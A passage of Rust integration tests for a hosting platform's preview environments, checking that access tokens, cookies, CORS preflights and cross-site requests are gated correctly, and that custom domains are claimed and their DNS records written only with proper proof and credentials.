    let (st, body) = open(token(&ci_key, ours, "roll-previews")).await;
    assert_eq!((st, &body["path"], &body["saw_oidc"]), (StatusCode::OK, &json!("/hello"), &json!(false)), "{body}");
    assert_eq!(open(token(&ci_key, "repo:acme/webshop:ref:refs/heads/main", "roll-previews")).await.0, StatusCode::UNAUTHORIZED, "another repo");
    assert_eq!(open(token(&ci_key, ours, "sts.amazonaws.com")).await.0, StatusCode::UNAUTHORIZED, "another audience");
    assert_eq!(open(token(&other_key, ours, "roll-previews")).await.0, StatusCode::UNAUTHORIZED, "another key");
    // A fork's preview never opens to it, as it never does to the bypass secret (the issuers
    // kept when left out).
    assert_eq!(put(json!({"access": {"token": visitors, "untrusted": true}}), false).await.0, StatusCode::OK);
    assert_eq!(open(token(&ci_key, ours, "roll-previews")).await.0, StatusCode::UNAUTHORIZED, "a fork's preview");
}

/// A private preview's services on roll apps reach each other as on roll's own runtime (roll
/// previews' #1451 and #1502): the preview's key, its own pages' preflights, a visitor handed on
/// from one service's host to the others' (a link past a sibling it doesn't open, a person's
/// ticket only where their login is taken), and a visitor's cookie refused on a request another
/// site's page made.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_private_previews_services_reach_each_other() {
    let w = world_with(|c| c.web_url = Some("https://roll.test".into())).await;
    struct Start;
    impl apps_control::integrations::VisitorSignIn for Start {
        fn start_url(&self, provider: &str, request: &str, _orgs: bool) -> Option<String> {
            Some(format!("https://api.roll.test/v1/accounts/oauth/{provider}/visit?r={request}"))
        }
    }
    w.apps.set_visitor_sign_in(Arc::new(Start));
    let sha = |v: &str| { use sha2::Digest; sha2::Sha256::digest(v.as_bytes()).iter().map(|b| format!("{b:02x}")).collect::<String>() };
    let (token, key) = ("visitor-token-0123456789abc", "rpk_0123456789abcdef0123");
    let as_operator = |path: String, body: Value, person: bool| {
        let mut r = Request::builder().method("PUT").uri(path).header("content-type", "application/json").body(Body::from(body.to_string())).unwrap();
        if person {
            r.extensions_mut().insert(roll_auth::SignedIn { user: "usr_ada".into(), handle: "ada".into(), admin: true, code_owner: None, session: "ses_1".into() });
        } else {
            r.extensions_mut().insert(roll_auth::Operator);
        }
        let api = w.api.clone();
        async move {
            let resp = api.oneshot(r).await.unwrap();
            let st = resp.status();
            (st, serde_json::from_slice::<Value>(&resp.into_body().collect().await.unwrap().to_bytes()).unwrap_or(Value::Null))
        }
    };
    let mut svcs = Vec::new();
    for name in ["web", "api"] {
        let (svc, _) = image_service(&w, name, json!({"port": 80})).await;
        let id = svc["id"].as_str().unwrap().to_string();
        let pv = format!("/v1/apps/services/{id}/environments/pv-1");
        let (st, e) = as_operator(pv.clone(), json!({"ephemeral": true, "access": {"token": token, "key_sha256": sha(key)}}), false).await;
        assert_eq!(st, StatusCode::OK, "{e}");
        assert!(!e.to_string().contains(&sha(key)), "never its hash");
        let (_, d) = call(&w.api, "POST", &format!("{pv}/deploys"), Some(json!({}))).await;
        settled(&w, &id, "pv-1", d["id"].as_str().unwrap()).await;
        svcs.push((id, e["url"].as_str().unwrap().to_string()));
    }
    let [(web, web_o), (api, api_o)] = <[(String, String); 2]>::try_from(svcs).unwrap();
    // The key is roll previews' to set, on its pv- environments only.
    let key_on = |id: &str, env: &str| (format!("/v1/apps/services/{id}/environments/{env}"), json!({"access": {"token": token, "key_sha256": sha("another")}}));
    let (path, body) = key_on(&api, "pv-1");
    assert_eq!(as_operator(path, body, true).await.0, StatusCode::FORBIDDEN, "a person's");
    let (path, body) = key_on(&api, "production");
    assert_eq!(as_operator(path, body, false).await.0, StatusCode::BAD_REQUEST, "not a preview's");
    let (web_h, api_h) = (host(&json!(web_o)), host(&json!(api_o)));
    let ask = |method: &str, at: &str, path: &str, headers: &[(&str, &str)]| {
        let mut r = Request::builder().method(method).uri(path).header("host", at);
        for (k, v) in headers {
            r = r.header(*k, *v);
        }
        let (public, req) = (w.public.clone(), r.body(Body::empty()).unwrap());
        async move {
            let resp = public.oneshot(req).await.unwrap();
            let (st, hd) = (resp.status(), resp.headers().clone());
            let b = resp.into_body().collect().await.unwrap().to_bytes();
            (st, hd, serde_json::from_slice::<Value>(&b).unwrap_or(Value::Null))
        }
    };
    // 1. One service calling the other with the preview's key: in, no cookie, no redirect.
    let (st, _, body) = ask("GET", &api_h, "/me", &[("x-roll-preview-key", key)]).await;
    assert_eq!((st, body["path"].as_str()), (StatusCode::OK, Some("/me")), "{body}");
    assert_eq!(ask("GET", &api_h, "/me", &[("x-roll-preview-key", "rpk_not-the-key")]).await.0, StatusCode::UNAUTHORIZED);
    // 2. A preflight from the preview's own page: roll's 204, never the app's; another site's
    // falls to the gate.
    let preflight = |origin: &str| ask("OPTIONS", &api_h, "/cart", &[("origin", origin), ("access-control-request-method", "POST"), ("access-control-request-headers", "content-type")]);
    let (st, hd, body) = preflight(&web_o).await;
    assert_eq!((st, &hd["access-control-allow-origin"], &hd["access-control-allow-credentials"], &hd["access-control-allow-headers"]), (StatusCode::NO_CONTENT, &web_o.parse::<axum::http::HeaderValue>().unwrap(), &"true".parse::<axum::http::HeaderValue>().unwrap(), &"content-type".parse::<axum::http::HeaderValue>().unwrap()));
    assert_eq!(body, Value::Null, "the app never answered");
    let (st, hd, _) = preflight("http://evil.example").await;
    assert!(st == StatusCode::UNAUTHORIZED && !hd.contains_key("access-control-allow-origin"), "{st} {hd:?}");
    // 3. A visitor let in at web is handed on to api and back, once: the token in each hop's URL
    // only, nothing of the URL told to the next host.
    let cookie = format!("roll_access_pv-1={token}");
    let navigate = |cookie: &str| ask("GET", &web_h, "/cart?x=1", &[("cookie", cookie), ("sec-fetch-dest", "document"), ("accept", "text/html")]);
    let (st, hd, _) = navigate(&cookie).await;
    let q = |v: &str| percent_encoding::utf8_percent_encode(v, percent_encoding::NON_ALPHANUMERIC).to_string();
    assert_eq!((st, hd["location"].to_str().unwrap()), (StatusCode::FOUND, format!("{api_o}/__roll/pass?roll_access={}&from={}&to=%2Fcart%3Fx%3D1", q(token), q(&web)).as_str()));
    assert_eq!(hd["referrer-policy"], "no-referrer");
    let mark = hd["set-cookie"].to_str().unwrap().split(';').next().unwrap().to_string();
    assert!(mark.starts_with("roll_pass_pv-1=") && !hd["set-cookie"].to_str().unwrap().contains("Max-Age"), "a link's round lasts as its cookie, the browser's session: {mark}");
    let pass = hd["location"].to_str().unwrap().trim_start_matches(&api_o).to_string();
    let (st, hd, _) = ask("GET", &api_h, &pass, &[]).await;
    assert_eq!((st, hd["location"].to_str().unwrap(), &hd["referrer-policy"]), (StatusCode::FOUND, format!("{web_o}/cart?x=1").as_str(), &"no-referrer".parse::<axum::http::HeaderValue>().unwrap()));
    let set: Vec<&str> = hd.get_all("set-cookie").iter().map(|v| v.to_str().unwrap()).collect();
    assert!(set.iter().any(|c| c.starts_with(&format!("{cookie};"))) && set.iter().any(|c| c.starts_with("roll_pass_pv-1=")), "{set:?}");
    let (st, _, body) = navigate(&format!("{cookie}; {mark}")).await;
    assert_eq!((st, body["cookie"].as_str()), (StatusCode::OK, Some("")), "once, and the app sees none of roll's cookies: {body}");
    let (st, hd, _) = ask("GET", &api_h, &format!("/__roll/pass?roll_access=wrong-token-0123456789&from={}&to=%2F", q(&web)), &[]).await;
    assert!(st == StatusCode::FOUND && hd.get("set-cookie").is_none() && hd["location"] == format!("{web_o}/").as_str(), "a grant that doesn't hold sets nothing: {hd:?}");
    let (st, hd, _) = ask("GET", &api_h, &format!("/__roll/pass?roll_access={token}&from=svc_elsewhere&to=%2F"), &[]).await;
    assert!(st == StatusCode::UNAUTHORIZED && hd.get("set-cookie").is_none(), "only from one of the preview's hosts");
    // A link followed again by someone already in: its token off the URL the app sees.
    let (_, _, body) = ask("GET", &api_h, "/cart?roll_share=x&y=1", &[("cookie", &cookie)]).await;
    assert_eq!(body["query"], "y=1", "{body}");
    // A grant in a URL becomes a cookie on a navigation only: any page can put the URL in an
    // `<img>`, and the cookie would sign the reviewer in as its owner's guest.
    struct Shared;
    #[async_trait]
    impl apps_control::integrations::PreviewShares for Shared {
        async fn live(&self, _service: &str, _env: &str, token: &str, _followed: bool) -> Option<apps_control::integrations::Share> {
            (token == "share-1").then_some(apps_control::integrations::Share { ends_ms: i64::MAX / 2, notes: true })
        }
        async fn note(&self, _service: &str, _env: &str, _token: &str, _body: &[u8]) -> Result<String, (u16, String)> {
            Err((404, String::new()))
        }
        async fn notes(&self, _service: &str, _env: &str, _token: &str, _path: &str) -> Vec<apps_control::integrations::Note> {
            Vec::new()
        }
    }
    w.apps.set_preview_shares(Arc::new(Shared));
    let shared = format!("/__roll/pass?roll_share=share-1&from={}&to=%2F", q(&web));
    let image = [("sec-fetch-mode", "no-cors"), ("sec-fetch-dest", "image")];
    let (st, hd, _) = ask("GET", &api_h, &shared, &image).await;
    assert!(st == StatusCode::FORBIDDEN && hd.get("set-cookie").is_none() && hd["cache-control"] == "no-store" && hd["referrer-policy"] == "no-referrer", "{st} {hd:?}");
    assert_eq!(ask("GET", &api_h, "/?roll_share=share-1", &image).await.0, StatusCode::FORBIDDEN, "nor the share link itself");
    let (st, hd, _) = ask("GET", &api_h, &shared, &[("sec-fetch-mode", "navigate"), ("sec-fetch-dest", "document")]).await;
    assert!(st == StatusCode::FOUND && hd["set-cookie"].to_str().unwrap().starts_with("roll_share_pv-1=share-1;"), "{st} {hd:?}");
    // 4. A cookie's request another site's page made (its Origin): 403, never the app's; the
    // preview's own page's goes on, and one without the cookie reads why.
    let (st, hd, _) = ask("POST", &api_h, "/cart", &[("cookie", &cookie), ("origin", "http://shop-pv-2.apps.localhost:7080")]).await;
    assert!(st == StatusCode::FORBIDDEN && !hd.contains_key("access-control-allow-origin"), "{st}");
    assert_eq!(ask("POST", &api_h, "/cart", &[("cookie", &cookie), ("origin", &web_o)]).await.0, StatusCode::OK);
    assert_eq!(ask("POST", &api_h, "/cart", &[("cookie", &cookie), ("origin", &format!("https://{api_h}"))]).await.0, StatusCode::FORBIDDEN, "its host on another scheme isn't its own");
    let (st, hd, _) = ask("GET", &api_h, "/me", &[("origin", &web_o), ("sec-fetch-dest", "empty")]).await;
    assert_eq!((st, hd.get("access-control-allow-origin").and_then(|v| v.to_str().ok())), (StatusCode::UNAUTHORIZED, Some(web_o.as_str())));
    // 5. No Origin (a `<script src>`): another host's page by its Referer, or a script naming no
    // page, is refused; the preview's own page's script, and an image naming none, go on.
    let subresource = |dest: &str, referer: Option<&str>| {
        let mut h = vec![("cookie", cookie.as_str()), ("sec-fetch-site", "same-site"), ("sec-fetch-mode", "no-cors"), ("sec-fetch-dest", dest)];
        h.extend(referer.map(|r| ("referer", r)));
        let asked = ask("GET", &api_h, "/app.js", &h);
        async move { asked.await.0 }
    };
    assert_eq!(subresource("script", Some("http://shop-pv-2.apps.localhost:7080/")).await, StatusCode::FORBIDDEN);
    assert_eq!(subresource("image", Some("http://shop-pv-2.apps.localhost:7080/")).await, StatusCode::FORBIDDEN, "whatever it asks for");
    assert_eq!(subresource("script", None).await, StatusCode::FORBIDDEN);
    assert_eq!(subresource("script", Some(&format!("{web_o}/cart"))).await, StatusCode::OK);
    assert_eq!(subresource("image", None).await, StatusCode::OK);
    // A fork's preview (as roll previews says) registers no service worker.
    let (st, _) = as_operator(format!("/v1/apps/services/{api}/environments/pv-1"), json!({"access": {"token": token, "untrusted": true}}), false).await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(ask("GET", &api_h, "/sw.js", &[("cookie", &cookie), ("service-worker", "script")]).await.0, StatusCode::FORBIDDEN);
    assert_eq!(ask("GET", &api_h, "/me", &[("x-roll-preview-key", key)]).await.0, StatusCode::OK, "the key it had stays");
    // A person can't drop them with the rest of the access, nor lose them putting it again.
    let pv_api = format!("/v1/apps/services/{api}/environments/pv-1");
    assert_eq!(as_operator(pv_api.clone(), json!({"access": null}), true).await.0, StatusCode::FORBIDDEN);
    let (st, e) = as_operator(pv_api, json!({"access": {"token": token}}), true).await;
    assert_eq!(st, StatusCode::OK, "{e}");
    assert_eq!(ask("GET", &api_h, "/sw.js", &[("cookie", &cookie), ("service-worker", "script")]).await.0, StatusCode::FORBIDDEN, "still a fork's");
    assert_eq!(ask("GET", &api_h, "/me", &[("x-roll-preview-key", key)]).await.0, StatusCode::OK, "its key too");
    // 6. pv-2: web and cart open to one link and to roll's people, api to another link and only
    // acme.com's GitHub people. The link's round passes api by and still reaches cart; a roll
    // person's ticket goes only to cart.
    let (cart, _) = image_service(&w, "cart", json!({"port": 80})).await;
    let cart = cart["id"].as_str().unwrap().to_string();
    let sso = json!({"provider": "github", "allow": ["@acme.com"]});
    let mut origins = Vec::new();
    for (id, access) in [(&web, json!({"token": token, "signed_in": true})), (&api, json!({"token": "another-token-0123456789ab", "sso": sso.clone()})), (&cart, json!({"token": token, "signed_in": true}))] {
        let pv = format!("/v1/apps/services/{id}/environments/pv-2");
        let (st, e) = as_operator(pv.clone(), json!({"ephemeral": true, "access": access}), false).await;
        assert_eq!(st, StatusCode::OK, "{e}");
        let (_, d) = call(&w.api, "POST", &format!("{pv}/deploys"), Some(json!({}))).await;
        settled(&w, id, "pv-2", d["id"].as_str().unwrap()).await;
        origins.push(e["url"].as_str().unwrap().to_string());
    }
    let [web2, api2, cart2] = <[String; 3]>::try_from(origins).unwrap();
    let (web2_h, api2_h, cart2_h) = (host(&json!(web2)), host(&json!(api2)), host(&json!(cart2)));
    let path_of = |location: &str, origin: &str| location.strip_prefix(origin).unwrap_or_else(|| panic!("{location} isn't at {origin}")).to_string();
    let link2 = format!("roll_access_pv-2={token}");
    let (st, hd, _) = ask("GET", &web2_h, "/x", &[("cookie", &link2), ("sec-fetch-dest", "document")]).await;
    assert_eq!((st, hd["location"].to_str().unwrap()), (StatusCode::FOUND, format!("{api2}/__roll/pass?roll_access={}&from={}&to=%2Fx", q(token), q(&web)).as_str()));
    let (st, hd, _) = ask("GET", &api2_h, &path_of(hd["location"].to_str().unwrap(), &api2), &[]).await;
    assert_eq!((st, hd.get("set-cookie"), hd["location"].to_str().unwrap()), (StatusCode::FOUND, None, format!("{cart2}/__roll/pass?roll_access={}&from={}&to=%2Fx", q(token), q(&web)).as_str()), "not api's link: on to cart");
    let (st, hd, _) = ask("GET", &cart2_h, &path_of(hd["location"].to_str().unwrap(), &cart2), &[]).await;
    let set: Vec<&str> = hd.get_all("set-cookie").iter().map(|v| v.to_str().unwrap()).collect();
    assert_eq!((st, hd["location"].to_str().unwrap()), (StatusCode::FOUND, format!("{web2}/x").as_str()));
    assert!(set.iter().any(|c| c.starts_with(&format!("{link2};"))) && set.iter().any(|c| c.starts_with("roll_pass_pv-2=")) && set.iter().all(|c| !c.contains("Max-Age")), "{set:?}");
    // Ada, signed in to roll at web: handed on past api (a roll login isn't one it takes) to cart,
    // the round remembered for as long as her session lasts.
    let state = "state-0123456789abcdef0123456789abcdef";
    let mut r = Request::builder().method("POST").uri(format!("/v1/apps/services/{web}/environments/pv-2/visit")).header("content-type", "application/json").body(Body::from(json!({"to": format!("{web2}/x"), "state": sha(state)}).to_string())).unwrap();
    r.extensions_mut().insert(roll_auth::SignedIn { user: "usr_ada".into(), handle: "ada".into(), admin: true, code_owner: None, session: "ses_1".into() });
    let t: Value = serde_json::from_slice(&w.api.clone().oneshot(r).await.unwrap().into_body().collect().await.unwrap().to_bytes()).unwrap();
    let url = t["url"].as_str().unwrap_or_else(|| panic!("{t}"));
    let state_cookie = format!("roll_visit_state_pv-2={state}");
    let (st, hd, _) = ask("GET", &web2_h, &path_of(url, &web2), &[("cookie", &state_cookie), ("sec-fetch-mode", "cors"), ("sec-fetch-dest", "empty")]).await;
    assert!(st == StatusCode::FORBIDDEN && hd.get("set-cookie").is_none(), "a ticket opens nothing but a navigation: {hd:?}");
    let (st, hd, _) = ask("GET", &web2_h, &path_of(url, &web2), &[("cookie", &state_cookie), ("sec-fetch-mode", "navigate"), ("sec-fetch-dest", "document")]).await;
    assert_eq!(st, StatusCode::FOUND, "and stays for one: {hd:?}");
    let session = hd["set-cookie"].to_str().unwrap().split(';').next().unwrap().to_string();
    // Her session and a share link's cookie (one another page planted): she's herself.
    let (_, _, alone) = ask("GET", &web2_h, "/me", &[("cookie", &session)]).await;
    let (st, _, both) = ask("GET", &web2_h, "/me", &[("cookie", &format!("roll_share_pv-2=share-1; {session}"))]).await;
    assert!(st == StatusCode::OK && alone["visitor"].is_string() && both["visitor"] == alone["visitor"] && both["cookie"] == "", "{alone} {both}");
    let signed_in = || ask("GET", &web2_h, "/x", &[("cookie", session.as_str()), ("sec-fetch-dest", "document")]);
    let (st, hd, _) = signed_in().await;
    let first = hd["location"].to_str().unwrap().to_string();
    assert!(st == StatusCode::FOUND && first.starts_with(&format!("{cart2}/__roll/pass?ticket=rlv_")), "{first}");
    let age: i64 = hd["set-cookie"].to_str().unwrap().split("Max-Age=").nth(1).and_then(|a| a.split(';').next()).and_then(|a| a.parse().ok()).unwrap_or(0);
    assert!(age > 43_000, "{:?}", hd["set-cookie"]);
    let (st, hd, _) = ask("GET", &cart2_h, &path_of(&first, &cart2), &[]).await;
    assert_eq!((st, hd["location"].to_str().unwrap()), (StatusCode::FOUND, format!("{web2}/x").as_str()));
    let cart_session = hd.get_all("set-cookie").iter().map(|v| v.to_str().unwrap()).find(|c| c.starts_with("roll_visit_pv-2=")).unwrap().split(';').next().unwrap().to_string();
    assert_eq!(ask("GET", &cart2_h, "/me", &[("cookie", &cart_session)]).await.0, StatusCode::OK);
    // A ticket to cart, then cart taking only acme.com's GitHub people: the ticket opens nothing,
    // and the roll session cart had ends.
    let (_, hd, _) = signed_in().await;
    let second = hd["location"].to_str().unwrap().to_string();
    let (st, e) = as_operator(format!("/v1/apps/services/{cart}/environments/pv-2"), json!({"access": {"token": token, "sso": sso}}), false).await;
    assert_eq!(st, StatusCode::OK, "{e}");
    let (st, hd, _) = ask("GET", &cart2_h, &path_of(&second, &cart2), &[]).await;
    assert!(st == StatusCode::FOUND && hd.get("set-cookie").is_none() && hd["location"] == format!("{web2}/x").as_str(), "{hd:?}");
    assert_ne!(ask("GET", &cart2_h, "/me", &[("cookie", &cart_session)]).await.0, StatusCode::OK, "a roll login where none is taken");
}

/// A hostname another environment holds is taken by whoever proves its DNS (Vercel's "linked to
/// another team"): a TXT record of the claimant's own at its challenge name, then one write moves
/// it, and the holder is told. Where every tenant's CNAME points at one target (Cloudflare for
/// SaaS), a CNAME proves nothing either. A claim nobody verifies expires (the hostname is free
/// again, and gone from the certificate's provider); a removed environment drops its claims.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_held_domain_is_claimed_by_proving_its_dns() {
    let w = world_with(|cfg| cfg.cname_target = Some("up.roll.test".into())).await;
    let (a, _) = image_service(&w, "squatter", json!({"port": 80})).await;
    let (b, _) = image_service(&w, "owner", json!({"port": 80})).await;
    let (a, b) = (a["id"].as_str().unwrap().to_string(), b["id"].as_str().unwrap().to_string());
    let domains = |id: &str| format!("/v1/apps/services/{id}/environments/production/domains");
    assert_eq!(call(&w.api, "POST", &domains(&a), Some(json!({"hostname": "shop.acme.dev"}))).await.0, StatusCode::CREATED);
    let (st, v) = call(&w.api, "POST", &domains(&b), Some(json!({"hostname": "shop.acme.dev"}))).await;
    assert!(st == StatusCode::CONFLICT && v["code"] == "domain_held" && v["error"].as_str().unwrap().contains("/claim"), "{v}");
    let claim = format!("{}/shop.acme.dev/claim", domains(&b));
    let (st, c) = call(&w.api, "POST", &claim, None).await;
    assert_eq!((st, c["claimed"].as_bool(), c["txt"]["name"].as_str()), (StatusCode::OK, Some(false), Some("_roll-challenge.shop.acme.dev")), "{c}");
    assert_eq!(call(&w.api, "POST", &claim, None).await.1["txt"], c["txt"], "the same token until it's used");
    // The holder's own challenge doesn't prove the claimant's.
    let held = call(&w.api, "GET", &domains(&a), None).await.1;
    let held_token = held.as_array().unwrap().iter().find(|d| d["hostname"] == "shop.acme.dev").unwrap()["token"].as_str().unwrap().to_string();
    w.dns.add("_roll-challenge.shop.acme.dev", "TXT", &held_token);
    assert_eq!(call(&w.api, "POST", &claim, None).await.1["claimed"], false);
    w.dns.add("_roll-challenge.shop.acme.dev", "TXT", c["txt"]["value"].as_str().unwrap());
    let (st, t) = call(&w.api, "POST", &claim, None).await;
    assert_eq!((st, t["claimed"].as_bool(), t["domain"]["status"].as_str()), (StatusCode::OK, Some(true), Some("active")), "{t}");
    assert!(!call(&w.api, "GET", &domains(&a), None).await.1.to_string().contains("shop.acme.dev"), "gone from the holder");
    let events = call(&w.api, "GET", "/v1/apps/events?after=0", None).await.1;
    assert!(events["events"].as_array().unwrap().iter().any(|e| e["kind"] == "domain.expired" && e["service"] == a.as_str() && e["data"]["reason"] == "claimed"), "the holder is told: {events}");
    assert_eq!(call(&w.api, "POST", &format!("{}/free.acme.dev/claim", domains(&b)), None).await.0, StatusCode::BAD_REQUEST, "a free name is added, not claimed");
    // A CNAME to the shared target is pending until its TXT challenge is there.
    let base = domains(&b);
    let (_, d) = call(&w.api, "POST", &base, Some(json!({"hostname": "www.victim.com"}))).await;
    assert_eq!((d["record"].as_str(), d["target"].as_str()), (Some("both"), Some("up.roll.test")), "{d}");
    w.dns.add("www.victim.com", "CNAME", "up.roll.test");
    let (_, v) = call(&w.api, "POST", &format!("{base}/www.victim.com/verify"), None).await;
    assert_eq!(v["status"], "pending", "a CNAME to the shared target isn't proof: {v}");
    w.dns.add("_roll-challenge.www.victim.com", "TXT", d["token"].as_str().unwrap());
    let (_, v) = call(&w.api, "POST", &format!("{base}/www.victim.com/verify"), None).await;
    assert_eq!(v["status"], "active", "{v}");
    // Unverified, it expires; the verified ones stay.
    assert_eq!(call(&w.api, "POST", &base, Some(json!({"hostname": "squat.example.com"}))).await.0, StatusCode::CREATED);
    assert!(w.apps.expire_domain_claims(apps_control::PENDING_CLAIM_TTL).await.unwrap().is_empty(), "nothing is a week old");
    assert_eq!(w.apps.expire_domain_claims(Duration::ZERO).await.unwrap(), ["squat.example.com"]);
    let (_, d) = call(&w.api, "GET", &base, None).await;
    let hosts: Vec<&str> = d.as_array().unwrap().iter().filter(|d| d["kind"] == "custom").map(|d| d["hostname"].as_str().unwrap()).collect();
    assert_eq!(hosts, ["shop.acme.dev", "www.victim.com"]);
    assert!(w.tls.calls.lock().contains(&"remove squat.example.com".to_string()));
    // Another environment with a domain, removed: the claim goes with it.
    let staging = format!("/v1/apps/services/{b}/environments/staging");
    assert_eq!(call(&w.api, "PUT", &staging, Some(json!({}))).await.0, StatusCode::OK);
    assert_eq!(call(&w.api, "POST", &format!("{staging}/domains"), Some(json!({"hostname": "staging.example.com"}))).await.0, StatusCode::CREATED);
    assert_eq!(call(&w.api, "DELETE", &staging, None).await.0, StatusCode::NO_CONTENT);
    assert!(w.tls.calls.lock().contains(&"remove staging.example.com".to_string()));
    assert_eq!(call(&w.api, "POST", &base, Some(json!({"hostname": "staging.example.com"}))).await.0, StatusCode::CREATED, "the hostname is free again");
}

/// A custom domain's records written at the customer's Cloudflare (Vercel's own DNS): the token a
/// `roll://` reference the caller may reveal, read once as them (nothing bound); then it's verified.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_domains_records_are_written_with_the_customers_token() {
    struct Cf;
    #[async_trait]
    impl apps_control::integrations::SecretSource for Cf {
        fn name(&self) -> &'static str {
            "fake"
        }
        async fn resolve(&self, _: &str, _: &str, _: &str) -> anyhow::Result<Vec<apps_control::integrations::SecretVar>> {
            Ok(vec![])
        }
        // Read once as the caller: nothing bound, no maker kept.
        async fn use_once(&self, _: apps_control::integrations::Asker<'_>, _: &str, env: &str, _: &str, reference: &str, use_id: &'static str, _: &str, to: Option<&'static str>) -> anyhow::Result<String> {
            assert_eq!(use_id, apps_control::integrations::DNS_USE);
            anyhow::ensure!((env, reference) == ("production", "roll://production/CF_TOKEN"), "you may not reveal {reference}");
            assert_eq!(to, Some("https://dns.example/v4"), "the writer's own API");
            Ok("cf-secret".into())
        }
    }
    struct Writer(Arc<apps_control::integrations::StaticDns>, Mutex<Vec<(String, String)>>);
    #[async_trait]
    impl apps_control::integrations::DnsWriter for Writer {
        async fn put_record(&self, token: &str, kind: &str, name: &str, content: &str, replace: bool) -> anyhow::Result<Vec<String>> {
            assert_eq!(token, "cf-secret");
            // The name still has the old host's address: a CNAME waits for `replace`.
            if kind == "CNAME" && !replace {
                return Ok(vec!["A 192.0.2.7".into()]);
            }
            self.1.lock().push((kind.to_string(), name.to_string()));
            self.0.add(name, if kind == "TXT" { "TXT" } else { "CNAME" }, content);
            Ok(Vec::new())
        }
        fn api(&self) -> &'static str {
            "https://dns.example/v4"
        }
    }
    let w = world_full(|_| {}, false, |d| d.secrets = Arc::new(Cf)).await;
    let writer = Arc::new(Writer(w.dns.clone(), Mutex::new(Vec::new())));
    w.apps.set_dns_writer(writer.clone());
    let (svc, _) = image_service(&w, "web", json!({"port": 80})).await;
    let base = format!("/v1/apps/services/{}/environments/production/domains", svc["id"].as_str().unwrap());
    let (st, d) = call(&w.api, "POST", &base, Some(json!({"hostname": "acme.dev"}))).await;
    assert_eq!((st, d["status"].as_str()), (StatusCode::CREATED, Some("pending")), "{d}");
    let configure = format!("{base}/acme.dev/configure");
    assert_eq!(call(&w.api, "POST", &configure, Some(json!({"cloudflare_token": "cf-secret"}))).await.0, StatusCode::BAD_REQUEST, "a reference, never the token");
    assert_eq!(call(&w.api, "POST", &configure, Some(json!({"cloudflare_token": "roll://production/OTHER"}))).await.0, StatusCode::FORBIDDEN);
    let (st, v) = call(&w.api, "POST", &configure, Some(json!({"cloudflare_token": "roll://production/CF_TOKEN"}))).await;
    assert!(st == StatusCode::CONFLICT && v.to_string().contains("A 192.0.2.7"), "the old host's address is named, not deleted: {v}");
    let (st, v) = call(&w.api, "POST", &configure, Some(json!({"cloudflare_token": "roll://production/CF_TOKEN", "replace": true}))).await;
    assert_eq!((st, v["status"].as_str()), (StatusCode::OK, Some("active")), "{v}");
    // An apex: the challenge first (each time), then its CNAME (Cloudflare flattens it).
    assert_eq!(writer.1.lock().last().cloned(), Some(("CNAME".to_string(), "acme.dev".to_string())));
    assert!(writer.1.lock().iter().any(|r| *r == ("TXT".to_string(), "_roll-challenge.acme.dev".to_string())));
    assert!(!v.to_string().contains("cf-secret"));
}

/// A custom domain's records written at Route 53, Cloud DNS and DigitalOcean (`provider` on
/// `…/configure`). The two clouds take no key: roll's issuer token for the environment is swapped
/// for a session (AWS STS, then SigV4; Google's token exchange, then the service account's), and
/// DigitalOcean takes the customer's token from a `roll://` reference, read once, under a use id
/// of its own. Each writes only at the name asked for, keeps what else is there, and deletes the
/// old host's addresses only with `replace`, naming them exactly. DigitalOcean, where a replace
/// isn't one change, deletes nothing while another record is in the CNAME's way, and says what it
/// deleted when the CNAME then fails. Every call that reached a provider is in the audit trail.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_domains_records_are_written_at_route_53_cloud_dns_and_digitalocean() {
    use sha2::{Digest, Sha256};
    struct Keys;
    #[async_trait]
    impl apps_control::integrations::SecretSource for Keys {
        fn name(&self) -> &'static str {
            "fake"
        }
        async fn resolve(&self, _: &str, _: &str, _: &str) -> anyhow::Result<Vec<apps_control::integrations::SecretVar>> {
            Ok(vec![])
        }
        async fn issue(&self, project: &str, service: &str, env: &str, aud: &str, ttl: Duration) -> anyhow::Result<Option<String>> {
            assert!(ttl <= Duration::from_secs(300), "swapped at once, so short");
            Ok(Some(format!("jwt.roll-apps:{project}:{service}:{env}.{aud}")))
        }
        async fn use_once(&self, _: apps_control::integrations::Asker<'_>, _: &str, _: &str, _: &str, reference: &str, use_id: &'static str, _: &str, to: Option<&'static str>) -> anyhow::Result<String> {
            assert_eq!((use_id, to), (apps_control::integrations::DNS_USE_DIGITALOCEAN, Some("https://api.digitalocean.com")), "DigitalOcean's own use and its own API: an opt-in for Cloudflare's sends nothing here");
            anyhow::ensure!(reference == "roll://production/DO_TOKEN", "you may not reveal {reference}");
            Ok("do-secret".into())
        }
    }
    /// The providers, faked: what they were sent, the DNS their writes land in, and whether the
    /// name's old host still has its address at each.
    #[derive(Default)]
    struct Providers {
        seen: Mutex<Vec<String>>,
        dns: std::sync::OnceLock<Arc<StaticDns>>,
        old: Mutex<BTreeMap<&'static str, bool>>,
        /// The challenges written at Route 53 and DigitalOcean, as each lists them again.
        txt: Mutex<BTreeMap<String, String>>,
    }
    const POOL: &str = "projects/1234/locations/global/workloadIdentityPools/roll/providers/roll-apps";
    let providers = Arc::new(Providers::default());
    let p = providers.clone();
    let app = axum::Router::new().fallback(move |method: axum::http::Method, uri: axum::http::Uri, h: axum::http::HeaderMap, b: bytes::Bytes| {
        let p = p.clone();
        async move {
            let (path, query) = (uri.path().to_string(), uri.query().unwrap_or_default().to_string());
            let header = |k: &str| h.get(k).and_then(|v| v.to_str().ok()).unwrap_or_default().to_string();
            let dns = p.dns.get().expect("the world's DNS").clone();
            let old = |at: &'static str| *p.old.lock().entry(at).or_insert(true);
            let json_body: Value = serde_json::from_slice(&b).unwrap_or(Value::Null);
            let answer = |v: Value| (StatusCode::OK, v.to_string());
            match (method.as_str(), path.as_str()) {
                ("POST", "/sts/") => {
                    let form: BTreeMap<String, String> = url::form_urlencoded::parse(&b).into_owned().collect();
                    p.seen.lock().push(format!("sts {} {} {}", form["Action"], form["RoleArn"], form["WebIdentityToken"]));
                    (StatusCode::OK, "<AssumeRoleWithWebIdentityResponse><AssumeRoleWithWebIdentityResult><Credentials><AccessKeyId>ASIAROLL</AccessKeyId><SecretAccessKey>aws-secret</SecretAccessKey><SessionToken>aws-session</SessionToken></Credentials></AssumeRoleWithWebIdentityResult></AssumeRoleWithWebIdentityResponse>".to_string())
                }
